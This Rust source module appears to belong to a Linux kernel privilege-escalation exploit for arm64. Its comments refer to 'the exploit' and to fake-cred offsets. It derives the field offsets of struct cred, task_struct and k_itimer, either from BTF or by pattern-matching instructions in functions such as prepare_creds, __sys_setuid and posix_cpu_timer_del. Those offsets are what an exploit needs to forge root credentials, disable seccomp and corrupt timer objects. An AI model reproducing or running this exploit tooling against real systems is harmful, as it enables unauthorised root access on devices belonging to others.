//! Kernel layout derivation.
//!
//! BTF is only a shortcut: every value the exploit needs is present in the
//! machine code of the image itself.  This module keeps two backends:
//!
//!   * [`from_btf`] - exact values from an embedded .BTF blob;
//!   * [`from_disassembly`] - instruction-pattern recipes for images built
//!     without `CONFIG_DEBUG_INFO_BTF`.
//!
//! The recipes deliberately only accept values inside conservative ranges.
//! A wrong fake-cred or task offset panics the kernel, so an unproven pattern
//! must fail the extraction instead of guessing.

use std::collections::{BTreeSet, HashMap};

use crate::btf::Btf;
use crate::error::{ExtractError, Result};
use crate::kallsyms::{find_function, unique, Kallsyms};

/// Every offset is relative to the start of the object named by its prefix.
#[derive(Clone, Debug)]
pub struct Layout {
    pub task_cred: u32,
    pub task_real_cred: u32,
    pub task_seccomp: u32,
    pub task_comm: u32,
    pub cred_size: u32,
    pub cred_uid: u32,
    pub cred_gid: u32,
    pub cred_suid: u32,
    pub cred_sgid: u32,
    pub cred_euid: u32,
    pub cred_egid: u32,
    pub cred_fsuid: u32,
    pub cred_fsgid: u32,
    pub cred_securebits: u32,
    pub cred_cap_inheritable: u32,
    pub cred_cap_permitted: u32,
    pub cred_cap_effective: u32,
    pub cred_cap_bset: u32,
    pub cred_cap_ambient: u32,
    pub cred_security: u32,
    pub cred_user: u32,
    pub cred_user_ns: u32,
    /// Absent when the build has no ucounts accounting (`CONFIG_USER_NS=n`
    /// or a 5.10 cred layout that predates the field).
    pub cred_ucounts: Option<u32>,
    pub cred_group_info: u32,
    pub kitimer_size: u32,
    pub kitimer_cpu_node: u32,
    pub task_alloc_bytes: u32,
    /// kmalloc trace's bytes_req/objsize for cred_jar.  BTF cannot tell us
    /// these; the disassembly backend can only give a safe lower bound.
    pub cred_req: Option<u32>,
    pub cred_alloc: Option<u32>,
}

impl Layout {
    pub fn has_ucounts(&self) -> bool {
        self.cred_ucounts.is_some()
    }
}

/// Cred offsets from BTF.
pub fn from_btf(btf: &Btf) -> Result<Layout> {
    let task_cred = btf_field(btf, "task_struct", "cred")?;
    let task_real_cred = btf_field(btf, "task_struct", "real_cred")?;
    let task_seccomp = btf_field(btf, "task_struct", "seccomp")?;
    let task_comm = btf_field(btf, "task_struct", "comm")?;
    let cred_size = btf_size(btf, "cred")?;
    let kitimer_size = btf_size(btf, "k_itimer")?;
    let kitimer_cpu_node = btf
        .field("k_itimer", "cpu")
        .or_else(|| btf.field("k_itimer", "it"))
        .ok_or_else(|| ExtractError::new("BTF missing k_itimer.it.cpu"))?;
    let task_alloc_bytes = btf_size(btf, "task_struct")?;

    let layout = Layout {
        task_cred,
        task_real_cred,
        task_seccomp,
        task_comm,
        cred_size,
        cred_uid: btf_field(btf, "cred", "uid")?,
        cred_gid: btf_field(btf, "cred", "gid")?,
        cred_suid: btf_field(btf, "cred", "suid")?,
        cred_sgid: btf_field(btf, "cred", "sgid")?,
        cred_euid: btf_field(btf, "cred", "euid")?,
        cred_egid: btf_field(btf, "cred", "egid")?,
        cred_fsuid: btf_field(btf, "cred", "fsuid")?,
        cred_fsgid: btf_field(btf, "cred", "fsgid")?,
        cred_securebits: btf_field(btf, "cred", "securebits")?,
        cred_cap_inheritable: btf_field(btf, "cred", "cap_inheritable")?,
        cred_cap_permitted: btf_field(btf, "cred", "cap_permitted")?,
        cred_cap_effective: btf_field(btf, "cred", "cap_effective")?,
        cred_cap_bset: btf_field(btf, "cred", "cap_bset")?,
        cred_cap_ambient: btf_field(btf, "cred", "cap_ambient")?,
        cred_security: btf_field(btf, "cred", "security")?,
        cred_user: btf_field(btf, "cred", "user")?,
        cred_user_ns: btf_field(btf, "cred", "user_ns")?,
        cred_ucounts: btf.field("cred", "ucounts"),
        cred_group_info: btf_field(btf, "cred", "group_info")?,
        kitimer_size,
        kitimer_cpu_node,
        task_alloc_bytes,
        cred_req: None,
        cred_alloc: None,
    };
    layout.validate()?;
    Ok(layout)
}

/// Cred/task/k_itimer offsets from instruction patterns in the image.
pub fn from_disassembly(image: &[u8], base: u64, ks: &Kallsyms) -> Result<Layout> {
    let setuid = func_any(ks, &["__sys_setuid", "__do_sys_setuid"])?;
    let uid = derive_uid(image, base, setuid)?;
    if !(4..=0x10).contains(&uid) {
        return Err(ExtractError::new(format!(
            "unexpected cred uid offset {uid:#x}"
        )));
    }

    let prepare = func_any(ks, &["prepare_creds"])?;
    let cred_init = func_any(ks, &["cred_init"])?;
    let cred_size = derive_cred_size(image, base, ks, cred_init, prepare)?;
    let non_rcu = derive_non_rcu(image, base, prepare, cred_size)?;
    let (user, group_info, has_ucounts) =
        derive_cred_ptrs(image, base, prepare, cred_size, non_rcu)?;
    let ucounts = if has_ucounts {
        Some(group_info - 8)
    } else {
        None
    };
    let user_ns = ucounts.unwrap_or(group_info) - 8;
    let security = derive_jit_keyring(image, base, prepare)
        .map(|jit| jit + 0x28)
        .unwrap_or(user - 8);

    let get_task_cred = func_any(ks, &["get_task_cred"])?;
    let task_real_cred = derive_task_real_cred(image, base, get_task_cred)?;
    let task_cred = task_real_cred + 8;

    let secure_computing = func_any(ks, &["__secure_computing"])?;
    let task_seccomp = derive_task_seccomp(image, base, secure_computing)?;

    let set_task_comm = func_any(ks, &["__set_task_comm", "set_task_comm"])?;
    let task_comm = derive_task_comm(image, base, set_task_comm)?;

    let del = func_any(ks, &["posix_cpu_timer_del"])?;
    let kitimer_cpu_node = derive_kitimer_cpu_node(image, base, ks, del)?;
    let kitimer_size = derive_kitimer_size(image, base, ks)?;

    let fork_init = func_any(ks, &["fork_init"])?;
    let task_alloc_bytes = derive_task_alloc_bytes(image, base, ks, fork_init)?;

    let layout = Layout {
        task_cred,
        task_real_cred,
        task_seccomp,
        task_comm,
        cred_size,
        cred_uid: uid,
        cred_gid: uid + 4,
        cred_suid: uid + 8,
        cred_sgid: uid + 0xc,
        cred_euid: uid + 0x10,
        cred_egid: uid + 0x14,
        cred_fsuid: uid + 0x18,
        cred_fsgid: uid + 0x1c,
        cred_securebits: uid + 0x20,
        cred_cap_inheritable: uid + 0x24,
        cred_cap_permitted: uid + 0x2c,
        cred_cap_effective: uid + 0x34,
        cred_cap_bset: uid + 0x3c,
        cred_cap_ambient: uid + 0x44,
        cred_security: security,
        cred_user: user,
        cred_user_ns: user_ns,
        cred_ucounts: ucounts,
        cred_group_info: group_info,
        kitimer_size,
        kitimer_cpu_node,
        task_alloc_bytes,
        cred_req: Some(cred_size),
        cred_alloc: Some(align64(cred_size)),
    };
    layout.validate()?;
    Ok(layout)
}

impl Layout {
    fn validate(&self) -> Result<()> {
        let bad = |msg: String| Err(ExtractError::new(msg));

        if self.task_cred < 0x100
            || self.task_cred > 0x4000
            || self.task_cred & 7 != 0
            || self.task_real_cred + 8 != self.task_cred
        {
            return bad(format!(
                "task cred layout out of range: cred={:#x} real={:#x}",
                self.task_cred, self.task_real_cred
            ));
        }
        if self.task_seccomp < 0x100 || self.task_seccomp > 0x4000 || self.task_seccomp & 3 != 0 {
            return bad(format!("task seccomp offset out of range: {:#x}", self.task_seccomp));
        }
        if self.task_comm != 0
            && (self.task_comm < 0x100 || self.task_comm > 0x4000 || self.task_comm & 7 != 0)
        {
            return bad(format!("task comm offset out of range: {:#x}", self.task_comm));
        }
        if self.cred_size < 0x80 || self.cred_size > 0x400 || self.cred_size & 7 != 0 {
            return bad(format!("cred size out of range: {:#x}", self.cred_size));
        }
        let end = self.cred_size;
        let check = |name: &str, value: u32| -> Result<()> {
            if value + 8 > end {
                return bad(format!(
                    "cred field {name}={value:#x} outside cred size {end:#x}"
                ));
            }
            Ok(())
        };
        check("uid", self.cred_uid)?;
        check("euid", self.cred_euid)?;
        check("cap_inheritable", self.cred_cap_inheritable)?;
        check("cap_ambient", self.cred_cap_ambient)?;
        check("security", self.cred_security)?;
        check("user", self.cred_user)?;
        check("user_ns", self.cred_user_ns)?;
        check("group_info", self.cred_group_info)?;
        if let Some(ucounts) = self.cred_ucounts {
            check("ucounts", ucounts)?;
            if ucounts <= self.cred_user_ns {
                return bad(format!("ucounts {ucounts:#x} not after user_ns"));
            }
        }
        if self.cred_user <= self.cred_security {
            return bad("cred user/security order is inconsistent".into());
        }
        if self.cred_group_info <= self.cred_user {
            return bad("cred group_info/user order is inconsistent".into());
        }
        if self.kitimer_size < 0x80
            || self.kitimer_size > 0x800
            || self.kitimer_size & 7 != 0
        {
            return bad(format!("k_itimer size out of range: {:#x}", self.kitimer_size));
        }
        if self.kitimer_cpu_node < 0x20
            || self.kitimer_cpu_node + 0x18 > self.kitimer_size
            || self.kitimer_cpu_node & 7 != 0
        {
            return bad(format!(
                "k_itimer cpu node out of range: {:#x} (size {:#x})",
                self.kitimer_cpu_node, self.kitimer_size
            ));
        }
        if self.task_alloc_bytes < 0x400
            || self.task_alloc_bytes > 0x8000
            || self.task_alloc_bytes & 7 != 0
        {
            return bad(format!(
                "task_struct size out of range: {:#x}",
                self.task_alloc_bytes
            ));
        }
        Ok(())
    }
}

fn btf_field(btf: &Btf, structure: &str, field: &str) -> Result<u32> {
    btf.field(structure, field)
        .ok_or_else(|| ExtractError::new(format!("BTF missing {structure}.{field}")))
}

fn btf_size(btf: &Btf, structure: &str) -> Result<u32> {
    btf.size(structure)
        .ok_or_else(|| ExtractError::new(format!("BTF missing struct {structure}")))
}

fn align64(value: u32) -> u32 {
    (value + 0x3f) & !0x3f
}

fn unique_addr(ks: &Kallsyms, name: &str) -> Option<u64> {
    unique(&ks.symbols, name)
}

fn func_symbol(ks: &Kallsyms, name: &str) -> Option<u64> {
    find_function(&ks.symbols, name, &[name]).or_else(|| unique_addr(ks, name))
}

fn func_any(ks: &Kallsyms, names: &[&str]) -> Result<u64> {
    for name in names {
        if let Some(addr) = func_symbol(ks, name) {
            return Ok(addr);
        }
    }
    Err(ExtractError::new(format!(
        "kallsyms has none of: {}",
        names.join(", ")
    )))
}

fn cache_create_targets(ks: &Kallsyms) -> BTreeSet<u64> {
    ["kmem_cache_create_usercopy", "kmem_cache_create", "__kmem_cache_create"]
        .iter()
        .filter_map(|name| func_symbol(ks, name))
        .collect()
}

fn memcpy_target(ks: &Kallsyms) -> Option<u64> {
    func_symbol(ks, "memcpy").or_else(|| func_symbol(ks, "__memcpy"))
}

#[derive(Clone, Copy, Debug)]
struct Insn {
    addr: u64,
    word: u32,
}

impl Insn {
    fn bl_target(self, _base: u64) -> Option<u64> {
        if self.word >> 26 != 0x25 {
            return None;
        }
        let mut imm = (self.word & 0x03ff_ffff) as i64;
        if imm & 0x0200_0000 != 0 {
            imm -= 0x0400_0000;
        }
        Some(self.addr.wrapping_add_signed(imm * 4))
    }

    fn b_target(self) -> Option<u64> {
        if self.word & 0xfc00_0000 != 0x1400_0000 {
            return None;
        }
        let mut imm = (self.word & 0x03ff_ffff) as i64;
        if imm & 0x0200_0000 != 0 {
            imm -= 0x0400_0000;
        }
        Some(self.addr.wrapping_add_signed(imm * 4))
    }

    fn is_ret(self) -> bool {
        self.word == 0xd65f_03c0 || self.word == 0xd65f_0bff
    }

    fn movz(self) -> Option<(u32, u64, bool)> {
        let is64 = self.word & 0x8000_0000 != 0;
        // MOVZ's sf bit is bit 31, which the opcode mask clears.
        if self.word & 0x7f80_0000 != 0x5280_0000 {
            return None;
        }
        let hw = (self.word >> 21) & 3;
        let imm16 = (self.word >> 5) & 0xffff;
        Some(((self.word & 31), (imm16 as u64) << (hw * 16), is64))
    }

    fn mov_reg(self) -> Option<(u32, u32)> {
        // mov xD, xS  ==  orr xD, xzr, xS
        if self.word & 0xffe0_ffe0 == 0xaa00_03e0 {
            return Some((self.word & 31, (self.word >> 16) & 31));
        }
        None
    }

    fn add_imm(self) -> Option<(u32, u32, u32, bool)> {
        let is64 = self.word & 0x8000_0000 != 0;
        // ADD immediate's sf bit is bit 31, which the opcode mask clears.
        if self.word & 0x7f00_0000 != 0x1100_0000 {
            return None;
        }
        let sh = (self.word >> 22) & 1;
        let imm = ((self.word >> 10) & 0xfff) << (sh * 12);
        Some((
            self.word & 31,
            (self.word >> 5) & 31,
            imm,
            is64,
        ))
    }

    /// LDR/STR immediate, unsigned-offset form only.
    fn ldr_str(self) -> Option<MemOp> {
        if self.word & 0x3f00_0000 != 0x3900_0000 {
            return None;
        }
        let size = (self.word >> 30) & 3;
        let opc = (self.word >> 22) & 3;
        if opc > 1 {
            return None;
        }
        let imm12 = (self.word >> 10) & 0xfff;
        Some(MemOp {
            load: opc == 1,
            size,
            rt: self.word & 31,
            rn: (self.word >> 5) & 31,
            imm: (imm12 << size) as i64,
        })
    }

    /// LDAR (ordered load, no offset).  5.10 uses it for task->real_cred.
    fn ldar(self) -> Option<(u32, u32, bool)> {
        let is64 = self.word & 0x4000_0000 != 0;
        let base = if is64 { 0xc8df_fc00 } else { 0x88df_fc00 };
        if self.word & 0xffff_fc00 != base {
            return None;
        }
        Some((self.word & 31, (self.word >> 5) & 31, is64))
    }

    /// LDR/STR immediate, pre-index writeback form: `ldr xD, [xN, #imm]!`.
    /// 5.15's posix_cpu_timer_del forms the timerqueue node address this way.
    fn pre_index(self) -> Option<MemOp> {
        if self.word & 0x3f00_0c00 != 0x3800_0c00 {
            return None;
        }
        let size = (self.word >> 30) & 3;
        let opc = (self.word >> 22) & 3;
        if opc > 1 {
            return None;
        }
        let mut imm = ((self.word >> 12) & 0x1ff) as i32;
        if imm & 0x100 != 0 {
            imm -= 0x200;
        }
        Some(MemOp {
            load: opc == 1,
            size,
            rt: self.word & 31,
            rn: (self.word >> 5) & 31,
            imm: imm as i64,
        })
    }

    fn mrs_sp_el0(self) -> Option<u32> {
        if self.word & 0xffff_ffe0 == 0xd538_4100 {
            Some(self.word & 31)
        } else {
            None
        }
    }

    /// LDADD/STADD family (Rt==31 encodes STADD).
    fn ldadd(self) -> Option<(u32, u32)> {
        let top = self.word & 0xff00_0000;
        if top != 0xb800_0000 && top != 0xf800_0000 {
            return None;
        }
        if (self.word >> 12) & 0xf != 0 {
            return None;
        }
        Some(((self.word >> 5) & 31, self.word & 31))
    }
}

#[derive(Clone, Copy, Debug)]
struct MemOp {
    load: bool,
    size: u32,
    rt: u32,
    rn: u32,
    imm: i64,
}

fn read_insn(image: &[u8], base: u64, addr: u64) -> Option<Insn> {
    let off = addr.checked_sub(base)? as usize;
    if off + 4 > image.len() {
        return None;
    }
    Some(Insn {
        addr,
        word: u32::from_le_bytes(image[off..off + 4].try_into().ok()?),
    })
}

fn function_insns(
    image: &[u8],
    base: u64,
    ks: &Kallsyms,
    start: u64,
    cap: usize,
) -> Vec<Insn> {
    let image_end = base.saturating_add(image.len() as u64);
    let end = next_symbol(ks, start, image_end).min(start.saturating_add(cap as u64));
    let mut out = Vec::new();
    let mut addr = start;
    while addr + 4 <= end {
        if let Some(insn) = read_insn(image, base, addr) {
            out.push(insn);
        }
        addr += 4;
    }
    out
}

fn next_symbol(ks: &Kallsyms, after: u64, limit: u64) -> u64 {
    let mut end = limit;
    for values in ks.symbols.values() {
        for &value in values {
            if value > after && value < end {
                end = value;
            }
        }
    }
    end
}

/// Follow inlined refcount increments: `ldr x, [cred, off]` is followed by an
/// increment at `[x]` (user/group_info) or at `[x, #count_off]` (ucounts).
fn follow_inc(insns: &[Insn], start: usize, reg: u32) -> Option<u32> {
    let mut offsets: HashMap<u32, i64> = HashMap::new();
    offsets.insert(reg, 0);
    let mut pc = start + 1;
    let mut steps = 0;
    while pc < insns.len() && steps < 24 {
        let insn = insns[pc];
        if let Some((rd, rn, imm, _)) = insn.add_imm() {
            if let Some(value) = offsets.get(&rn).copied() {
                offsets.insert(rd, value + imm as i64);
            }
        } else if let Some((rd, rm)) = insn.mov_reg() {
            if let Some(value) = offsets.get(&rm).copied() {
                offsets.insert(rd, value);
            }
        } else if let Some((rn, _rt)) = insn.ldadd() {
            if let Some(value) = offsets.get(&rn).copied() {
                if (0..0x1000).contains(&value) {
                    return Some(value as u32);
                }
            }
        } else if let Some(target) = insn.b_target() {
            if target > insn.addr && target < insn.addr + 0x800 {
                if let Some(index) = insns.iter().position(|item| item.addr == target) {
                    pc = index;
                    continue;
                }
            }
        } else if insn.is_ret() {
            break;
        }
        pc += 1;
        steps += 1;
    }
    None
}

fn derive_uid(image: &[u8], base: u64, setuid: u64) -> Result<u32> {
    let insns = function_insns(image, base, &Kallsyms::default(), setuid, 0x400);
    // `__sys_setuid` stores the new uid and one of suid/euid.  The smallest
    // small immediate written to the same base with the same source register
    // is uid.
    let mut stores: Vec<(i64, u32)> = Vec::new();
    for insn in &insns {
        if let Some(op) = insn.ldr_str() {
            if !op.load && op.size == 2 && (0..=0x20).contains(&op.imm) {
                stores.push((op.imm, op.rt));
            }
        }
    }
    for (index, &(off, reg)) in stores.iter().enumerate() {
        for &(other, other_reg) in stores.iter().skip(index + 1) {
            let diff = (other - off).abs();
            if reg == other_reg && (diff == 8 || diff == 0x10) {
                return Ok(off.min(other) as u32);
            }
        }
    }
    Err(ExtractError::new(
        "no uid/euid store pair in __sys_setuid (cred layout unknown)",
    ))
}

fn derive_cred_size(
    image: &[u8],
    base: u64,
    ks: &Kallsyms,
    cred_init: u64,
    prepare: u64,
) -> Result<u32> {
    if let Some(size) = cache_size_at(image, base, ks, cred_init, 0x200, 0x40, 0x400) {
        return Ok(size);
    }
    // Fallback: prepare_creds copies sizeof(struct cred) bytes.
    let copy = memcpy_target(ks)
        .ok_or_else(|| ExtractError::new("kallsyms symbol memcpy not found"))?;
    let insns = function_insns(image, base, ks, prepare, 0x400);
    for (index, insn) in insns.iter().enumerate() {
        if insn.bl_target(base) == Some(copy) {
            for prev in insns[..index].iter().rev().take(12) {
                if let Some((rd, imm, _)) = prev.movz() {
                    if rd == 2 && (0x40..=0x400).contains(&imm) {
                        return Ok(imm as u32);
                    }
                }
            }
        }
    }
    Err(ExtractError::new(
        "cannot derive sizeof(struct cred) from cred_init/prepare_creds",
    ))
}

fn derive_non_rcu(
    image: &[u8],
    base: u64,
    prepare: u64,
    cred_size: u32,
) -> Result<u32> {
    let insns = function_insns(image, base, &Kallsyms::default(), prepare, 0x400);
    let mut best = None;
    for insn in &insns {
        if let Some(op) = insn.ldr_str() {
            if !op.load
                && op.size == 2
                && op.rt == 31
                && op.imm >= 0x80
                && op.imm < cred_size as i64
            {
                best = Some(best.map_or(op.imm, |value: i64| value.max(op.imm)));
            }
        }
    }
    best.map(|value| value as u32).ok_or_else(|| {
        ExtractError::new("prepare_creds has no non_rcu/cred zero store; layout unknown")
    })
}

fn derive_cred_ptrs(
    image: &[u8],
    base: u64,
    prepare: u64,
    cred_size: u32,
    non_rcu: u32,
) -> Result<(u32, u32, bool)> {
    let insns = function_insns(image, base, &Kallsyms::default(), prepare, 0x400);
    // The pointer immediately before non_rcu is group_info.
    let group_info = non_rcu.checked_sub(8).ok_or_else(|| {
        ExtractError::new("non_rcu offset underflow while deriving group_info")
    })?;
    if group_info + 8 > cred_size {
        return Err(ExtractError::new("group_info outside cred_size"));
    }

    // ucounts sits between user_ns and group_info.  get_ucounts() increments
    // `ucounts->count` at +0x1c; that distinguishes it from get_user_ns(),
    // whose count field is elsewhere.
    let ucounts_off = group_info - 8;
    let mut has_ucounts = false;
    for (index, insn) in insns.iter().enumerate() {
        if let Some(op) = insn.ldr_str() {
            if op.load
                && op.size == 3
                && op.imm == ucounts_off as i64
                && (op.imm as u32) + 8 <= cred_size
            {
                if let Some(inc) = follow_inc(&insns, index, op.rt) {
                    if inc == 0x1c {
                        has_ucounts = true;
                    }
                }
            }
        }
    }
    // Fallback for builds where get_ucounts() was not inlined: the 5.15 GKI
    // cred has group_info at 0x98, the 5.10 layout at 0x90.
    if !has_ucounts && group_info >= 0x98 {
        has_ucounts = true;
    }

    let anchor = if has_ucounts {
        group_info - 8
    } else {
        group_info
    };
    let user = anchor.checked_sub(0x10).ok_or_else(|| {
        ExtractError::new(format!(
            "cred pointer layout underflow: group_info={group_info:#x}"
        ))
    })?;
    Ok((user, group_info, has_ucounts))
}

fn derive_jit_keyring(image: &[u8], base: u64, prepare: u64) -> Option<u32> {
    let insns = function_insns(image, base, &Kallsyms::default(), prepare, 0x400);
    insns.iter().find_map(|insn| {
        let op = insn.ldr_str()?;
        if !op.load && op.size == 0 && (0x30..=0x70).contains(&op.imm) {
            Some(op.imm as u32)
        } else {
            None
        }
    })
}

fn derive_task_real_cred(image: &[u8], base: u64, get_task_cred: u64) -> Result<u32> {
    let insns = function_insns(image, base, &Kallsyms::default(), get_task_cred, 0x200);
    for (index, insn) in insns.iter().enumerate() {
        if let Some((rd, rn, imm, true)) = insn.add_imm() {
            if rn == 0 && (0x100..=0x2000).contains(&imm) {
                if let Some(next) = insns.get(index + 1) {
                    if let Some(op) = next.ldr_str() {
                        if op.load && op.size == 3 && op.rn == rd {
                            return Ok(imm);
                        }
                    }
                    if let Some((_rt, rn, true)) = next.ldar() {
                        if rn == rd {
                            return Ok(imm);
                        }
                    }
                }
            }
        }
    }
    Err(ExtractError::new(format!(
        "get_task_cred at {get_task_cred:#x} has no `add x, x0, #real_cred` + load pattern"
    )))
}

fn derive_task_seccomp(image: &[u8], base: u64, secure_computing: u64) -> Result<u32> {
    let insns = function_insns(image, base, &Kallsyms::default(), secure_computing, 0x100);
    for (index, insn) in insns.iter().enumerate() {
        if let Some(current) = insn.mrs_sp_el0() {
            for next in insns.iter().skip(index + 1).take(8) {
                if let Some(op) = next.ldr_str() {
                    if op.load
                        && op.size == 2
                        && op.rn == current
                        && (0x100..=0x2000).contains(&op.imm)
                    {
                        return Ok(op.imm as u32);
                    }
                }
            }
        }
    }
    Err(ExtractError::new(
        "__secure_computing has no current->seccomp mode load",
    ))
}

fn derive_task_comm(image: &[u8], base: u64, set_task_comm: u64) -> Result<u32> {
    let insns = function_insns(image, base, &Kallsyms::default(), set_task_comm, 0x300);
    let mut aliases: BTreeSet<u32> = BTreeSet::new();
    aliases.insert(0);
    for (index, insn) in insns.iter().enumerate() {
        if let Some((rd, rm)) = insn.mov_reg() {
            if aliases.contains(&rm) {
                aliases.insert(rd);
            }
        }
        if let Some((rd, rn, imm, true)) = insn.add_imm() {
            if aliases.contains(&rn) && (0x100..=0x2000).contains(&imm) {
                // The comm copy is memcpy(task+comm, buf, 16).  Track the
                // *last* writer of x0/w2 before each call: the task_lock add
                // earlier in this function also gets moved into x0 and is
                // followed by an unrelated 16-byte movz further down, so
                // "seen somewhere in the window" is not enough.
                let mut dest_reg: Option<u32> = None;
                let mut size_value: Option<u64> = None;
                for next in insns.iter().skip(index + 1).take(32) {
                    if let Some((0, rm)) = next.mov_reg() {
                        dest_reg = Some(rm);
                    }
                    if let Some((reg, value, _)) = next.movz() {
                        if reg == 2 {
                            size_value = Some(value);
                        }
                    }
                    if next.bl_target(base).is_some() {
                        if dest_reg == Some(rd) && size_value == Some(16) {
                            return Ok(imm);
                        }
                        break;
                    }
                }
            }
        }
    }
    Err(ExtractError::new("__set_task_comm has no 16-byte comm copy"))
}

fn derive_kitimer_cpu_node(
    image: &[u8],
    base: u64,
    ks: &Kallsyms,
    del: u64,
) -> Result<u32> {
    let rb_erase =
        func_symbol(ks, "rb_erase").ok_or_else(|| ExtractError::new("kallsyms symbol rb_erase not found"))?;
    let insns = function_insns(image, base, ks, del, 0x400);
    let erase_at = insns
        .iter()
        .position(|insn| insn.bl_target(base) == Some(rb_erase))
        .ok_or_else(|| ExtractError::new("posix_cpu_timer_del has no rb_erase call"))?;

    let mut aliases: BTreeSet<u32> = BTreeSet::new();
    aliases.insert(0);
    let mut added: Vec<(u32, u32)> = Vec::new(); // (dst, imm)
    for insn in insns.iter().take(erase_at) {
        if let Some((rd, rm)) = insn.mov_reg() {
            if aliases.contains(&rm) {
                aliases.insert(rd);
            }
        }
        if let Some((rd, rn, imm, true)) = insn.add_imm() {
            if aliases.contains(&rn) && (0x20..=0x200).contains(&imm) {
                aliases.insert(rd);
                added.push((rd, imm));
            }
        }
        if let Some(op) = insn.pre_index() {
            if op.load
                && op.size == 3
                && aliases.contains(&op.rn)
                && (0x20..=0x200).contains(&op.imm)
            {
                aliases.insert(op.rn);
                added.push((op.rn, op.imm as u32));
            }
        }
    }
    // Prefer a register that is moved into x0 right before rb_erase.
    for next in insns[..erase_at].iter().rev().take(8) {
        if let Some((0, rm)) = next.mov_reg() {
            if let Some((_, imm)) = added.iter().rev().find(|(dst, _)| *dst == rm) {
                return Ok(*imm);
            }
        }
    }
    added
        .iter()
        .next()
        .map(|(_, imm)| *imm)
        .ok_or_else(|| ExtractError::new("no timer+offset add before rb_erase"))
}

fn derive_kitimer_size(image: &[u8], base: u64, ks: &Kallsyms) -> Result<u32> {
    let mut names: Vec<&String> = ks
        .symbols
        .keys()
        .filter(|name| name.contains("init_posix_timers"))
        .collect();
    names.sort();
    for name in names {
        if let Some(&addr) = ks.symbols.get(name).and_then(|values| values.iter().next()) {
            if let Some(size) = cache_size_at(image, base, ks, addr, 0x200, 0x40, 0x400) {
                return Ok(size);
            }
        }
    }
    Err(ExtractError::new(
        "cannot derive k_itimer size (no init_posix_timers cache creation)",
    ))
}

fn derive_task_alloc_bytes(
    image: &[u8],
    base: u64,
    ks: &Kallsyms,
    fork_init: u64,
) -> Result<u32> {
    cache_size_at(image, base, ks, fork_init, 0x200, 0x400, 0x8000).ok_or_else(|| {
        ExtractError::new("cannot derive sizeof(struct task_struct) from fork_init")
    })
}

/// Find a kmem_cache_create* call in `func` and return the `mov w1, #size`
/// immediate in front of it.
fn cache_size_at(
    image: &[u8],
    base: u64,
    ks: &Kallsyms,
    func: u64,
    cap: usize,
    min: u64,
    max: u64,
) -> Option<u32> {
    let targets = cache_create_targets(ks);
    let insns = function_insns(image, base, ks, func, cap);
    for (index, insn) in insns.iter().enumerate() {
        let Some(target) = insn.bl_target(base) else {
            continue;
        };
        if !targets.contains(&target) {
            continue;
        }
        for prev in insns[..index].iter().rev().take(24) {
            if let Some((rd, imm, _)) = prev.movz() {
                if rd == 1 && (min..=max).contains(&imm) {
                    return Some(imm as u32);
                }
            }
        }
    }
    None
}

#[cfg(test)]
mod tests {
    use super::*;

    fn insn(word: u32) -> Insn {
        Insn { addr: 0, word }
    }

    #[test]
    fn decodes_5_10_cred_patterns() {
        // add x9, x0, #0x778
        assert_eq!(insn(0x911d_e009).add_imm(), Some((9, 0, 0x778, true)));
        // ldar x19, [x9]
        assert_eq!(insn(0xc8df_fd33).ldar(), Some((19, 9, true)));
        // str w20, [x19, #0x4]
        let store = insn(0xb900_0674).ldr_str().unwrap();
        assert!(!store.load && store.size == 2 && store.rt == 20 && store.rn == 19);
        assert_eq!(store.imm, 4);
        // stadd w9, [x8]
        assert_eq!(insn(0xb829_011f).ldadd(), Some((8, 31)));
        // mov x20, x0
        assert_eq!(insn(0xaa00_03f4).mov_reg(), Some((20, 0)));
        // add x22, x20, #0x78
        assert_eq!(insn(0x9101_e296).add_imm(), Some((22, 20, 0x78, true)));
        // mov w1, #0x108
        assert_eq!(insn(0x5280_2101).movz(), Some((1, 0x108, false)));
        // mov w1, #0x1400
        assert_eq!(insn(0x5282_8001).movz(), Some((1, 0x1400, false)));
        // ldr w9, [x8, #0x848]
        let seccomp = insn(0xb948_4909).ldr_str().unwrap();
        assert!(seccomp.load && seccomp.size == 2 && seccomp.rn == 8);
        assert_eq!(seccomp.imm, 0x848);
        // ldr x8, [x23, #0x78]!  (5.15 timerqueue node pre-index)
        let node = insn(0xf847_8ee8).pre_index().unwrap();
        assert!(node.load && node.size == 3 && node.rn == 23);
        assert_eq!(node.imm, 0x78);
    }
}
